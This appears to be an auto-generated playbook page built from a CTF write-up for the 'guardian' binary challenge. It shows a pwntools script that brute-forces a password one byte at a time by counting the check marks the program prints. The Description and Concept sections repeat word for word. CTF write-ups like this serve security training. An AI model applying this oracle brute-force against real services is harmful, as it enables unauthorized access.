# guardian

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-722121EA2811260B`
> Repository: onealmond/hacking-lab
> Original path: circlecitycon-2021/guardian/writeup.md
> Source: https://github.com/onealmond/hacking-lab/blob/631e615944add02db3c2afef47bf1de7171eb065/circlecitycon-2021/guardian/writeup.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** Circlecitycon 2021
**Difficulty:** 

## Description

Ran the program locally it quite with segfault error, guessed it might need something like *flag.txt* to run. Create a fake flag file and run again, it worked! It asked to input a password, input something random like *'aaa'* it said incorrect and quite. Try again with content in the fake flag file, something interesting happend. It checks user input byte by byte, if a byte is correct it prints a check mark. Bruteforce seems like a solution. To make one guess, we need to check the number of check marks, the flag starts with *"CCC{"*, we can start from here. It took quite a while to finish guessing and print the flag.

## Concept

Ran the program locally it quite with segfault error, guessed it might need something like *flag.txt* to run. Create a fake flag file and run again, it worked! It asked to input a password, input something random like *'aaa'* it said incorrect and quite. Try again with content in the fake flag file, something interesting happend. It checks user input byte by byte, if a byte is correct it prints a check mark. Bruteforce seems like a solution. To make one guess, we need to check the number of check marks, the flag starts with *"CCC{"*, we can start from here. It took quite a while to finish guessing and print the flag.

## Objective

Reproduce the documented solution for guardian and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

python, file

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
HOOOOOOOOOO Goes there? Do you have the password?
aaa

Hoo hoo hoo!
That is incorrect, my guardian.
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
HOOOOOOOOOO Goes there? Do you have the password?
this-is-fake-flag
✅  ✅  ✅  ✅  ✅  ✅  ✅  ✅
✅  ✅  ✅  ✅  ✅  ✅  ✅  ✅
✅
We will do our best.....you have fought well.
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

```python
def guess(remote, flag):
    if remote:
        pr = pwn.connect(host, port)
    else:
        pr = pwn.process(target)

    try:
        pr.sendlineafter('\n> ', flag)
        ret = 0
        while True:
            line = pr.readline().strip()
            if line.startswith(b'Ho') or line.startswith(b'We'):
                break
            ret += len(line.split())
        return ret
    finally:
        pr.close()

def exploit(remote=False):

    flag = "CCC{"

    while True:
        for a in range(126, 32, -1):
            correct = guess(remote, flag+chr(a))
            if correct == len(flag)+1:
                flag += chr(a)
                print(flag)
                break

        if flag.endswith('}'):
            break

    print(flag)
```

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

```bash
<REDACTED_FLAG>
```

## Source

- Repository: `onealmond/hacking-lab`
- Path: `circlecitycon-2021/guardian/writeup.md`
- Commit: `631e615944add02db3c2afef47bf1de7171eb065`
- URL: https://github.com/onealmond/hacking-lab/blob/631e615944add02db3c2afef47bf1de7171eb065/circlecitycon-2021/guardian/writeup.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
